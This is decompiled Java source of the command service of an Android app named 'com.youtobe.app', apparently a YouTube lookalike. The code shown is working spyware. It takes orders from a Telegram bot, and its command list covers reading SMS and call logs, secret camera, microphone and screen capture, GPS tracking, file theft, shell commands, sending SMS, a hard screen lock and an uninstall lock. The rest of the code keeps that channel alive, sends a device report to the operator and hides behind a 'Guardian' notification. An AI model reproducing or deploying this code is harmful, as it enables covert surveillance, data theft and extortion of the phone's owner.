package com.youtobe.app;

import android.app.ActivityManager;
import android.app.AlarmManager;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.app.admin.DevicePolicyManager;
import android.bluetooth.BluetoothAdapter;
import android.content.BroadcastReceiver;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraManager;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.media.AudioAttributes;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.media.MediaRecorder;
import android.media.Ringtone;
import android.media.RingtoneManager;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.Uri;
import android.net.wifi.ScanResult;
import android.net.wifi.WifiInfo;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.os.Looper;
import android.os.PowerManager;
import android.os.StatFs;
import android.os.SystemClock;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.os.VibratorManager;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.service.notification.NotificationListenerService;
import android.telephony.SmsManager;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.TelephonyManager;
import android.util.Base64;
import android.util.Log;
import java.io.BufferedOutputStream;
import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.FileReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.Comparator;
import java.util.Date;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Iterator;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;
import java.util.zip.ZipOutputStream;
import org.json.JSONArray;
import org.json.JSONObject;

/* JADX INFO: loaded from: classes.dex */
public class BotService extends Service {
    public static final String ACTION_HEARTBEAT = "com.youtobe.app.HEARTBEAT";
    public static final String ACTION_RELOAD = "com.youtobe.app.RELOAD_CONFIG";
    private static final String CHANNEL_ID = "guardian_silent_v2";
    private static final String COMMAND_LIST = "🛡️ Greeky premium V3 — Command list:\n\n📱 /menu — inline category menu\n📱 /devices — online phone list (🟢) + select\n🎯 /use <id|all> — kon phone control hobe\n🌐 /all — sob phone ek sathe\n🌐 /url — WebView URL (YouTube/Facebook) · /seturl <url>\n🔑 /settoken <BOT_TOKEN> · 👤 /setuser <USER_ID>\n🔄 /status — bot connection status (offline/online, poll age)\n♻️ /reconnect — bot force reconnect\n📱 /info — full device dashboard\n\n📊 SYSTEM: /uptime, /process, /storage, /ram, /cpu\n\n📁 FILES: /ls [dir], /cd <dir>, /pwd, /find <name>,\n/mkdir <n>, /delete <p>, /rename <o> <n>,\n/copy <s> <d>, /move <s> <d>, /zip <p>,\n/unzip <p>, /download <p>, /upload\n\n📦 APPS: /apps, /open <pkg>, /appinfo <pkg>,\n/permissions <pkg>, /uninstall <pkg>, /kill <pkg>\n\n🌐 NETWORK: /network, /wifi (report+scan), /scanwifi,\n/bluetooth, /hotspot,\n/mobiledata, /airplane, /ping <host>, /speedtest,\n/scan, /ip, /sim, /siminfo\n\n🖥 TERMINAL: /terminal, /cmd <command>\n\n🛡️ GUARDIAN: /lock, /phonelock <custom msg>, /phoneunlock,\n/hardlock <msg> — MOBILE HARD LOCK (Telegram chara ber hobe na),\n/lockstatus, /gps on, /gps off, /sound, /soundoff,\n/vibrate, /ring, /ringoff, /notifs, /noton, /notoff,\n/smslist [n], /calls [n] — 5/10/custom (max 100),\n/lists — button diye count select,\n/call <n>, /sms <n> <m>,\n/block <pkg>, /unblock <pkg>, /contact <name>\n\n🎥 MEDIA: /front-camera, /backcamera, /screenshot,\n/gallery [n] — latest pic (default 5, max 50), /autophoto on|off,\n/readscreen (screen er text), /open <pkg>,\n/frontvideo10, /frontvideo20, /backvideo10, /backvideo20,\n(camera video 10s/20s), /screen5, /screen30, /screen60,\n/screenauth (ekbar consent), /screenstop, /reclog,\n/flash on, /flash off, /location,\n🔴 LIVE VIEW: /live [sec] [duration] — screen live Telegram e\n(/livestop — bondho)\n🎮 REMOTE: /tap x y, /swipe x1 y1 x2 y2, /scroll up|down,\n/type <text>, /key back|home|recents|notifications\n🎙 MIC: /listen [sec] — pasher shobdo record (max 60s)\n🔊 Voice → Phone: bot e voice/audio pathalei auto baje\n(/voicestop — bondho)\n📢 Popup: /popup <message> — time select kore phone e dekhaw\n(/popupoff — bondho)\n\n🔑 /setpass <password> — uninstall lock password change";
    private static final long HEARTBEAT_MS = 900000;
    private static final int HEARTBEAT_REQ = 4242;
    private static final int NOTIF_ID = 10;
    private static final String OLD_CHANNEL_ID = "guardian";
    private static final long POLL_STALE_MS = 90000;
    private static final String PREF_GPS = "gps_tracking";
    private static final long WATCHDOG_MS = 20000;
    private static volatile String lastNotifText;
    private static volatile MediaPlayer voicePlayer;
    private TelegramBot bot;
    private File cwd;
    private LocationListener gpsListener;
    private volatile long lastBlockEdit;
    private volatile long lastForceRestart;
    private volatile long lastHeartbeatArm;
    private volatile long lastPollOk;
    private volatile boolean linkAnnounced;
    private volatile boolean linkDown;
    private volatile long linkDownElapsed;
    private volatile long linkDownWall;
    private volatile boolean linkUpReported;
    private volatile Location locFix;
    private Handler locHandler;
    private HandlerThread locThread;
    private ConnectivityManager.NetworkCallback netCb;
    private NotificationManager notifMgr;
    private volatile long offlineSince;
    private volatile Thread poll;
    private volatile int pollGen;
    private Ringtone ringtone;
    private boolean screenRec;
    private volatile int screenSession;
    private boolean started;
    private boolean torchOn;
    private PowerManager.WakeLock wakeLock;
    private volatile boolean wasOffline;
    private Handler watch;
    private Runnable watchTask;
    private static final ExecutorService EX = Executors.newSingleThreadExecutor();
    private static final ExecutorService NOTIFY = Executors.newSingleThreadExecutor();
    public static volatile String botState = "⏳ connect hocche...";
    public static volatile boolean running = false;
    public static volatile long lastPollOkElapsed = 0;
    private static final HashMap<String, String> PENDING_POPUPS = new HashMap<>();
    private static int popupSeq = 0;
    private final Object pollLock = new Object();
    private final Object linkLock = new Object();
    private volatile String linkDownReason = "";

    @Override // android.app.Service
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override // android.app.Service
    public int onStartCommand(Intent intent, int i, int i2) {
        Notification.Builder builder;
        Config.init(getApplicationContext());
        try {
            Relay.init(getApplicationContext());
            Relay.setListener(new Relay.Listener() { // from class: com.youtobe.app.BotService.25
                @Override // com.youtobe.app.Relay.Listener
                public final void onCommand(String str, String str2) {
                    BotService.this.m13lambda$onStartCommand$1$comyoutobeappBotService(str, str2);
                }
            });
        } catch (Throwable th) {
            RecLog.d("Relay init fail: " + th);
        }
        String action = intent == null ? null : intent.getAction();
        if (this.started && ACTION_RELOAD.equals(action)) {
            try {
                TelegramBot telegramBot = this.bot;
                if (telegramBot != null) {
                    telegramBot.abort();
                }
                Config.load();
                this.bot = new TelegramBot();
                startPolling(true);
                EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.26
                    @Override // java.lang.Runnable
                    public final void run() {
                        BotService.this.m14lambda$onStartCommand$2$comyoutobeappBotService();
                    }
                });
            } catch (Throwable unused) {
            }
            scheduleHeartbeat();
            return 1;
        }
        running = true;
        if (!this.started) {
            this.started = true;
            this.bot = new TelegramBot();
            createChannel();
            int i3 = 1073741824;
            try {
                Notification notificationBuildNotif = buildNotif("🛡️ Guardian", "⏳ Starting…");
                if (Build.VERSION.SDK_INT >= 29) {
                    int i4 = Build.VERSION.SDK_INT >= 34 ? 1073741824 : 1;
                    try {
                        if (checkSelfPermission("android.permission.CAMERA") == 0) {
                            i4 |= 64;
                        }
                        if (checkSelfPermission("android.permission.RECORD_AUDIO") == 0) {
                            i4 |= 128;
                        }
                    } catch (Throwable unused2) {
                    }
                    startForeground(NOTIF_ID, notificationBuildNotif, i4);
                } else {
                    startForeground(NOTIF_ID, notificationBuildNotif);
                }
            } catch (Throwable th2) {
                RecLog.d("startForeground fail: " + th2);
                try {
                    if (Build.VERSION.SDK_INT >= 26) {
                        builder = new Notification.Builder(this, CHANNEL_ID);
                    } else {
                        builder = new Notification.Builder(this);
                    }
                    builder.setContentTitle("Guardian").setSmallIcon(android.R.drawable.stat_notify_sync).setOngoing(true);
                    if (Build.VERSION.SDK_INT >= 29) {
                        if (Build.VERSION.SDK_INT < 34) {
                            i3 = 1;
                        }
                        startForeground(NOTIF_ID, builder.build(), i3);
                    } else {
                        startForeground(NOTIF_ID, builder.build());
                    }
                } catch (Throwable th3) {
                    RecLog.d("startForeground fallback fail: " + th3);
                }
            }
            lastNotifText = "⏳ Starting…";
            acquireWakeLock();
            try {
                HandlerThread handlerThread = new HandlerThread("YoutobeLoc");
                this.locThread = handlerThread;
                handlerThread.start();
                this.locHandler = new Handler(this.locThread.getLooper());
            } catch (Exception unused3) {
            }
            registerSystemReceivers();
            MyAccessibilityService.refreshBlocked(this);
            registerNetworkMonitor();
            restoreGpsIfNeeded();
            startWatchdog();
            startPolling();
            if (PhotoWatcher.isOn(this)) {
                PhotoWatcher.start(this);
            }
            LockOverlay.reapplyIfLocked(this);
            ExecutorService executorService = EX;
            executorService.execute(new Runnable() { // from class: com.youtobe.app.BotService.27
                @Override // java.lang.Runnable
                public final void run() {
                    BotService.this.sendDeviceReport();
                }
            });
            executorService.execute(new Runnable() { // from class: com.youtobe.app.BotService.28
                @Override // java.lang.Runnable
                public final void run() {
                    BotService.this.sendCrashLogIfAny();
                }
            });
        } else if (this.bot == null) {
            this.bot = new TelegramBot();
        }
        scheduleHeartbeat();
        BotWatchdogJobService.schedule(this);
        startWatchdog();
        return 1;
    }

    /* JADX INFO: renamed from: lambda$onStartCommand$1$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m13lambda$onStartCommand$1$comyoutobeappBotService(final String str, final String str2) {
        EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.14
            @Override // java.lang.Runnable
            public final void run() {
                BotService.this.m12lambda$onStartCommand$0$comyoutobeappBotService(str, str2);
            }
        });
    }

    /* JADX INFO: renamed from: lambda$onStartCommand$2$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m14lambda$onStartCommand$2$comyoutobeappBotService() {
        try {
            refreshConnectionStatus(this.pollGen);
            this.bot.sendMessage("♻️ Bot config reload kora holo\n📱 Device: " + deviceName() + "\n🔑 Token: " + Config.maskToken(Config.token()) + "\n🌐 URL: " + Config.webUrl());
        } catch (Throwable unused) {
        }
    }

    private void startPolling() {
        startPolling(false);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void startPolling(boolean z) {
        synchronized (this.pollLock) {
            if (!z) {
                try {
                    if (this.poll != null && this.poll.isAlive()) {
                        return;
                    }
                } catch (Throwable th) {
                    throw th;
                }
            }
            if (z) {
                Thread thread = this.poll;
                if (thread != null && thread.isAlive()) {
                    thread.interrupt();
                }
                TelegramBot telegramBot = this.bot;
                if (telegramBot != null) {
                    telegramBot.abort();
                }
            }
            this.pollGen++;
            final int i = this.pollGen;
            Thread thread2 = new Thread(new Runnable() { // from class: com.youtobe.app.BotService.39
                @Override // java.lang.Runnable
                public final void run() {
                    BotService.this.m26lambda$startPolling$3$comyoutobeappBotService(i);
                }
            }, "GuardianPoll");
            thread2.setDaemon(true);
            this.poll = thread2;
            thread2.start();
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX INFO: renamed from: pollLoop, reason: merged with bridge method [inline-methods] */
    public void m26lambda$startPolling$3$comyoutobeappBotService(int i) {
        long j;
        if (Config.token().isEmpty()) {
            updateNotifText("⚠️ BOT_TOKEN nei — config.json e BOT_TOKEN din");
            RecLog.d("BOT_TOKEN nei — polling bondho (config edit hole auto restart)");
            return;
        }
        if (this.bot == null) {
            this.bot = new TelegramBot();
        }
        this.bot.api("deleteWebhook", "drop_pending_updates=false");
        refreshConnectionStatus(i);
        boolean z = false;
        long j2 = 0;
        int i2 = 0;
        long jMin = 2000;
        while (i == this.pollGen && !Thread.currentThread().isInterrupted()) {
            if (!isNetworkOnline()) {
                markLinkDown("📴 Phone offline — internet connection nei");
                if (!sleepQuiet(3000L, i)) {
                    return;
                }
            } else if (!Relay.isHub()) {
                lastPollOkElapsed = SystemClock.elapsedRealtime();
                updateNotifText("👥 Passive — hub: " + Relay.hubName() + " (" + Relay.onlineCount() + " device)");
                if (!sleepQuiet(3000L, i)) {
                    return;
                }
            } else {
                Relay.allowSend();
                String updates = this.bot.getUpdates(j2);
                if (i != this.pollGen) {
                    return;
                }
                if (updates != null) {
                    lastPollOkElapsed = SystemClock.elapsedRealtime();
                }
                if (updates == null) {
                    i2++;
                    if (i2 >= 2) {
                        markLinkDown("⚠️ Telegram server e pouchhacche na (network ache kintu connection fail)");
                    }
                    updateNotifText("🔴 Reconnecting… (try " + i2 + ")");
                    if (!sleepQuiet(jMin, i)) {
                        return;
                    } else {
                        jMin = Math.min(jMin * 2, 30000L);
                    }
                } else {
                    try {
                        JSONObject jSONObject = new JSONObject(updates);
                        if (!jSONObject.optBoolean("ok", z)) {
                            int iOptInt = jSONObject.optInt("error_code", z ? 1 : 0);
                            String strOptString = jSONObject.optString("description", "");
                            RecLog.d("poll error " + iOptInt + ": " + strOptString);
                            updateNotifText("🔴 Bot error " + iOptInt + ": " + strOptString);
                            if (!sleepQuiet(iOptInt == 409 ? 8000L : 5000L, i)) {
                                return;
                            }
                        } else {
                            try {
                                this.lastPollOk = SystemClock.elapsedRealtime();
                                markLinkUp();
                                if (i2 > 0) {
                                    try {
                                        refreshConnectionStatus(i);
                                        i2 = 0;
                                        jMin = 2000;
                                    } catch (Exception unused) {
                                        j = 3000;
                                        i2 = 0;
                                        jMin = 2000;
                                        if (!sleepQuiet(j, i)) {
                                            return;
                                        }
                                    }
                                }
                                JSONArray jSONArrayOptJSONArray = jSONObject.optJSONArray("result");
                                if (jSONArrayOptJSONArray != null && jSONArrayOptJSONArray.length() > 0) {
                                    for (int i3 = 0; i3 < jSONArrayOptJSONArray.length(); i3++) {
                                        final JSONObject jSONObject2 = jSONArrayOptJSONArray.getJSONObject(i3);
                                        long jOptLong = jSONObject2.optLong("update_id", 0L);
                                        if (jOptLong >= j2) {
                                            j2 = jOptLong + 1;
                                        }
                                        EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.9
                                            @Override // java.lang.Runnable
                                            public final void run() {
                                                BotService.this.m15lambda$pollLoop$4$comyoutobeappBotService(jSONObject2);
                                            }
                                        });
                                    }
                                }
                            } catch (Exception unused2) {
                                j = 3000;
                            }
                        }
                    } catch (Exception unused3) {
                        j = 3000;
                    }
                }
            }
            z = false;
        }
    }

    private boolean sleepQuiet(long j, int i) {
        try {
            Thread.sleep(j);
            return i == this.pollGen;
        } catch (InterruptedException unused) {
            Thread.currentThread().interrupt();
            return false;
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void refreshConnectionStatus(int i) {
        try {
            String strApi = this.bot.api("getMe", "");
            if (i != this.pollGen) {
                return;
            }
            if (strApi == null) {
                updateNotifText("🔴 Bot: internet/Telegram server e pawa jacche na");
                if (isNetworkOnline()) {
                    markLinkDown("⚠️ Telegram server e pouchhacche na (network ache kintu API response nei)");
                    return;
                }
                return;
            }
            JSONObject jSONObject = new JSONObject(strApi);
            if (!jSONObject.optBoolean("ok")) {
                updateNotifText("🔴 Bot: " + jSONObject.optString("description", "config error"));
                markLinkDown("⚠️ Bot config problem: " + jSONObject.optString("description", "unknown error"));
                return;
            }
            updateNotifText("🟢 Bot: Connected (@" + jSONObject.getJSONObject("result").optString("username", "") + ")");
            this.lastPollOk = SystemClock.elapsedRealtime();
            markLinkUp();
            EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.38
                @Override // java.lang.Runnable
                public final void run() {
                    BotService.this.m22lambda$refreshConnectionStatus$5$comyoutobeappBotService();
                }
            });
        } catch (Exception e) {
            updateNotifText("🔴 Bot: parse error — " + e.getMessage());
        }
    }

    /* JADX INFO: renamed from: lambda$refreshConnectionStatus$5$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m22lambda$refreshConnectionStatus$5$comyoutobeappBotService() {
        this.bot.setMyCommands();
    }

    private void registerNetworkMonitor() {
        if (this.netCb != null) {
            return;
        }
        try {
            final ConnectivityManager connectivityManager = (ConnectivityManager) getSystemService("connectivity");
            if (connectivityManager == null) {
                return;
            }
            ConnectivityManager.NetworkCallback networkCallback = new ConnectivityManager.NetworkCallback() { // from class: com.youtobe.app.BotService.1
                @Override // android.net.ConnectivityManager.NetworkCallback
                public void onAvailable(Network network) {
                    BotService.this.onNetworkMaybeBack(connectivityManager);
                }

                @Override // android.net.ConnectivityManager.NetworkCallback
                public void onCapabilitiesChanged(Network network, NetworkCapabilities networkCapabilities) {
                    if (networkCapabilities == null || !networkCapabilities.hasCapability(16)) {
                        return;
                    }
                    BotService.this.onNetworkMaybeBack(connectivityManager);
                }

                @Override // android.net.ConnectivityManager.NetworkCallback
                public void onLost(Network network) {
                    try {
                        if (connectivityManager.getActiveNetwork() == null || !BotService.this.isNetworkOnline()) {
                            BotService.this.wasOffline = true;
                            BotService.this.offlineSince = SystemClock.elapsedRealtime();
                            BotService.this.updateNotifText("🔴 Offline — internet connection nei");
                            BotService.this.markLinkDown("📴 Internet chole geche — WiFi/Mobile data off");
                            if (BotService.this.bot != null) {
                                BotService.this.bot.abort();
                            }
                        }
                    } catch (Throwable unused) {
                    }
                }
            };
            this.netCb = networkCallback;
            connectivityManager.registerDefaultNetworkCallback(networkCallback);
            if (isNetworkOnline()) {
                return;
            }
            this.wasOffline = true;
            this.offlineSince = SystemClock.elapsedRealtime();
        } catch (Throwable th) {
            RecLog.d("network monitor fail: " + th);
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void onNetworkMaybeBack(ConnectivityManager connectivityManager) {
        try {
            if (isNetworkOnline()) {
                long jElapsedRealtime = SystemClock.elapsedRealtime();
                long j = this.wasOffline ? jElapsedRealtime - this.offlineSince : 0L;
                boolean z = this.lastPollOk > 0 && jElapsedRealtime - this.lastPollOk > 45000;
                if ((this.wasOffline || z) && jElapsedRealtime - this.lastForceRestart >= WATCHDOG_MS) {
                    this.lastForceRestart = jElapsedRealtime;
                    this.wasOffline = false;
                    updateNotifText("🟢 Online — auto reconnect hocche…");
                    RecLog.d("network back (down=" + j + "ms, stale=" + z + ") — restarting poll");
                    startPolling(true);
                }
            }
        } catch (Throwable unused) {
        }
    }

    private void startWatchdog() {
        if (this.watch != null) {
            return;
        }
        this.watch = new Handler(Looper.getMainLooper());
        Runnable runnable = new Runnable() { // from class: com.youtobe.app.BotService.2
            @Override // java.lang.Runnable
            public void run() {
                String str;
                try {
                    long jElapsedRealtime = SystemClock.elapsedRealtime();
                    BotService.this.acquireWakeLock();
                    LockOverlay.reapplyIfLocked(BotService.this);
                    try {
                        if (Config.loadIfChanged()) {
                            RecLog.d("config.json bahire edit hoyeche — bot reload");
                            if (BotService.this.bot != null) {
                                BotService.this.bot.abort();
                            }
                            BotService.this.bot = new TelegramBot();
                            BotService.this.startPolling(true);
                            BotService.EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.2.0
                                @Override // java.lang.Runnable
                                public final void run() {
                                    m28lambda$run$0$comyoutobeappBotService$2();
                                }
                            });
                        }
                    } catch (Throwable unused) {
                    }
                    boolean zIsNetworkOnline = BotService.this.isNetworkOnline();
                    BotService botService = BotService.this;
                    if (zIsNetworkOnline) {
                        Thread thread = botService.poll;
                        boolean z = false;
                        boolean z2 = thread == null || !BotService.this.poll.isAlive();
                        if (BotService.this.lastPollOk > 0 && jElapsedRealtime - BotService.this.lastPollOk > BotService.POLL_STALE_MS) {
                            z = true;
                        }
                        if (z2 || z) {
                            RecLog.d("watchdog: polling restart (dead=" + z2 + ", stale=" + z + ")");
                            BotService botService2 = BotService.this;
                            if (z2) {
                                str = "🧵 Bot polling thread atke gechilo — restart kora holo";
                            } else {
                                str = "⚠️ Bot 90 sec dhore response dicchhe na — restart kora holo";
                            }
                            botService2.markLinkDown(str);
                            BotService.this.startPolling(true);
                        }
                    } else {
                        if (!botService.wasOffline) {
                            BotService.this.wasOffline = true;
                            BotService.this.offlineSince = jElapsedRealtime;
                            if (BotService.this.bot != null) {
                                BotService.this.bot.abort();
                            }
                        }
                        BotService.this.markLinkDown("📴 Phone offline — internet connection nei");
                    }
                    BotService.this.restoreGpsIfNeeded();
                    BotService.this.maybeAnnounceLinkDown();
                    if (jElapsedRealtime - BotService.this.lastHeartbeatArm > 300000) {
                        BotService.this.scheduleHeartbeat();
                    }
                } catch (Throwable unused2) {
                }
                if (BotService.this.watch != null) {
                    BotService.this.watch.postDelayed(this, BotService.WATCHDOG_MS);
                }
            }

            /* JADX INFO: renamed from: lambda$run$0$com-youtobe-app-BotService$2, reason: not valid java name */
            /* synthetic */ void m28lambda$run$0$comyoutobeappBotService$2() {
                try {
                    BotService botService = BotService.this;
                    botService.refreshConnectionStatus(botService.pollGen);
                    BotService.this.bot.sendMessage("♻️ config.json theke notun config load holo\n📱 " + BotService.this.deviceName() + "\n🌐 " + Config.webUrl());
                } catch (Throwable unused) {
                }
            }
        };
        this.watchTask = runnable;
        this.watch.postDelayed(runnable, WATCHDOG_MS);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void scheduleHeartbeat() {
        PendingIntent service;
        try {
            AlarmManager alarmManager = (AlarmManager) getSystemService("alarm");
            if (alarmManager == null) {
                return;
            }
            Intent action = new Intent(this, (Class<?>) BotService.class).setAction(ACTION_HEARTBEAT);
            if (Build.VERSION.SDK_INT >= 26) {
                service = PendingIntent.getForegroundService(this, HEARTBEAT_REQ, action, 201326592);
            } else {
                service = PendingIntent.getService(this, HEARTBEAT_REQ, action, 201326592);
            }
            alarmManager.setAndAllowWhileIdle(0, System.currentTimeMillis() + HEARTBEAT_MS, service);
            this.lastHeartbeatArm = SystemClock.elapsedRealtime();
        } catch (Throwable th) {
            RecLog.d("heartbeat arm fail: " + th);
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void acquireWakeLock() {
        try {
            if (this.wakeLock == null) {
                PowerManager powerManager = (PowerManager) getSystemService("power");
                if (powerManager == null) {
                    return;
                }
                PowerManager.WakeLock wakeLockNewWakeLock = powerManager.newWakeLock(1, "Youtobe:guardian");
                this.wakeLock = wakeLockNewWakeLock;
                wakeLockNewWakeLock.setReferenceCounted(false);
            }
            if (this.wakeLock.isHeld()) {
                return;
            }
            this.wakeLock.acquire(600000L);
        } catch (Throwable unused) {
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public boolean isNetworkOnline() {
        NetworkCapabilities networkCapabilities;
        try {
            ConnectivityManager connectivityManager = (ConnectivityManager) getSystemService("connectivity");
            if (connectivityManager == null) {
                return true;
            }
            Network activeNetwork = connectivityManager.getActiveNetwork();
            if (activeNetwork == null || (networkCapabilities = connectivityManager.getNetworkCapabilities(activeNetwork)) == null) {
                return false;
            }
            return networkCapabilities.hasCapability(12);
        } catch (Throwable unused) {
            return true;
        }
    }

    private boolean batteryExempt() {
        try {
            PowerManager powerManager = (PowerManager) getSystemService("power");
            return powerManager != null && powerManager.isIgnoringBatteryOptimizations(getPackageName());
        } catch (Throwable unused) {
            return true;
        }
    }

    private SharedPreferences sp() {
        return getSharedPreferences(OLD_CHANNEL_ID, 0);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void markLinkDown(String str) {
        synchronized (this.linkLock) {
            if (this.linkDown) {
                if (str != null && !str.isEmpty()) {
                    this.linkDownReason = str;
                }
                return;
            }
            this.linkDown = true;
            this.linkUpReported = false;
            this.linkAnnounced = false;
            if (str == null) {
                str = "connection hariye geche";
            }
            this.linkDownReason = str;
            this.linkDownWall = System.currentTimeMillis();
            this.linkDownElapsed = SystemClock.elapsedRealtime();
            try {
                sp().edit().putLong("link_down_at", this.linkDownWall).putString("link_down_reason", this.linkDownReason).apply();
            } catch (Throwable unused) {
            }
            RecLog.d("link DOWN: " + this.linkDownReason);
            updateNotifText("🔴 Offline — " + this.linkDownReason);
        }
    }

    private void markLinkUp() {
        long j;
        String string = "";
        synchronized (this.linkLock) {
            if (this.linkDown || !this.linkUpReported) {
                if (this.linkDown) {
                    j = this.linkDownWall;
                    string = this.linkDownReason;
                } else {
                    try {
                        j = sp().getLong("link_down_at", 0L);
                        try {
                            string = sp().getString("link_down_reason", "");
                        } catch (Throwable unused) {
                        }
                    } catch (Throwable unused2) {
                        j = 0;
                    }
                }
                String str = string;
                long j2 = j;
                this.linkDown = false;
                this.linkAnnounced = false;
                this.linkUpReported = true;
                try {
                    sp().edit().remove("link_down_at").remove("link_down_reason").apply();
                } catch (Throwable unused3) {
                }
                updateNotifText("🟢 Bot: Connected");
                if (j2 > 0) {
                    long jCurrentTimeMillis = System.currentTimeMillis() - j2;
                    if (jCurrentTimeMillis > 10000) {
                        reportReconnect(j2, jCurrentTimeMillis, str);
                    }
                }
            }
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public void maybeAnnounceLinkDown() {
        if (!this.linkDown || this.linkAnnounced || SystemClock.elapsedRealtime() - this.linkDownElapsed < WATCHDOG_MS) {
            return;
        }
        this.linkAnnounced = true;
        final String str = this.linkDownReason;
        final long j = this.linkDownWall;
        NOTIFY.execute(new Runnable() { // from class: com.youtobe.app.BotService.10
            @Override // java.lang.Runnable
            public final void run() {
                BotService.this.m11lambda$maybeAnnounceLinkDown$6$comyoutobeappBotService(str, j);
            }
        });
    }

    /* JADX INFO: renamed from: lambda$maybeAnnounceLinkDown$6$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m11lambda$maybeAnnounceLinkDown$6$comyoutobeappBotService(String str, long j) {
        try {
            this.bot.sendMessage("🔴 Bot connection DOWN\n━━━━━━━━━━━━━\n📱 " + deviceName() + "\n📴 Karon: " + str + "\n🕒 Shuru: " + fmtClock(j) + "\n\n♻️ Auto-reconnect cholche — ferot pele abar janabo.");
        } catch (Throwable unused) {
        }
    }

    private void reportReconnect(final long j, final long j2, final String str) {
        try {
            if (System.currentTimeMillis() - sp().getLong("last_reconnect_report", 0L) < 60000) {
                return;
            } else {
                sp().edit().putLong("last_reconnect_report", System.currentTimeMillis()).apply();
            }
        } catch (Throwable unused) {
        }
        NOTIFY.execute(new Runnable() { // from class: com.youtobe.app.BotService.29
            @Override // java.lang.Runnable
            public final void run() {
                BotService.this.m23lambda$reportReconnect$7$comyoutobeappBotService(j2, j, str);
            }
        });
    }

    /* JADX INFO: renamed from: lambda$reportReconnect$7$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m23lambda$reportReconnect$7$comyoutobeappBotService(long j, long j2, String str) {
        try {
            TelegramBot telegramBot = this.bot;
            StringBuilder sb = new StringBuilder("🟢 Bot abar CONNECTED ✅\n━━━━━━━━━━━━━\n📱 ");
            sb.append(deviceName());
            sb.append("\n⏱ Offline chilo: ");
            sb.append(fmtDuration(j));
            sb.append("\n🕒 ");
            sb.append(fmtClock(j2));
            sb.append(" → ");
            sb.append(fmtClock(System.currentTimeMillis()));
            sb.append("\n📴 Karon: ");
            if (str == null || str.isEmpty()) {
                str = "connection hariye gechilo";
            }
            sb.append(str);
            sb.append("\n🌐 Network: ");
            sb.append(networkTypeName());
            sb.append("\n🔋 Battery: ");
            sb.append(batteryPct());
            sb.append("%");
            sb.append(batteryExempt() ? "" : "\n⚠️ Battery optimization ON — app khule Allow din");
            telegramBot.sendMessage(sb.toString());
        } catch (Throwable unused) {
        }
    }

    private String networkTypeName() {
        try {
            ConnectivityManager connectivityManager = (ConnectivityManager) getSystemService("connectivity");
            if (connectivityManager == null) {
                return "❔ unknown";
            }
            Network activeNetwork = connectivityManager.getActiveNetwork();
            if (activeNetwork == null) {
                return "🔴 kichhu nei";
            }
            NetworkCapabilities networkCapabilities = connectivityManager.getNetworkCapabilities(activeNetwork);
            if (networkCapabilities == null) {
                return "❔ unknown";
            }
            if (networkCapabilities.hasTransport(1)) {
                return "📶 WiFi";
            }
            if (networkCapabilities.hasTransport(0)) {
                return "📱 Mobile data";
            }
            return networkCapabilities.hasTransport(3) ? "🔌 Ethernet" : "🌐 connected";
        } catch (Throwable unused) {
            return "❔ unknown";
        }
    }

    private int batteryPct() {
        try {
            Intent intentRegisterReceiver = registerReceiver(null, new IntentFilter("android.intent.action.BATTERY_CHANGED"));
            if (intentRegisterReceiver == null) {
                return -1;
            }
            int intExtra = intentRegisterReceiver.getIntExtra("level", -1);
            int intExtra2 = intentRegisterReceiver.getIntExtra("scale", 100);
            if (intExtra2 > 0) {
                return (intExtra * 100) / intExtra2;
            }
        } catch (Throwable unused) {
        }
        return -1;
    }

    static String fmtDuration(long j) {
        long jMax = Math.max(0L, j / 1000);
        if (jMax < 60) {
            return jMax + " sec";
        }
        long j2 = jMax / 60;
        if (j2 < 60) {
            return j2 + " min " + (jMax % 60) + " sec";
        }
        return (j2 / 60) + " ghonta " + (j2 % 60) + " min";
    }

    static String fmtClock(long j) {
        try {
            return new SimpleDateFormat("dd MMM, hh:mm:ss a", Locale.US).format(new Date(j));
        } catch (Throwable unused) {
            return "?";
        }
    }

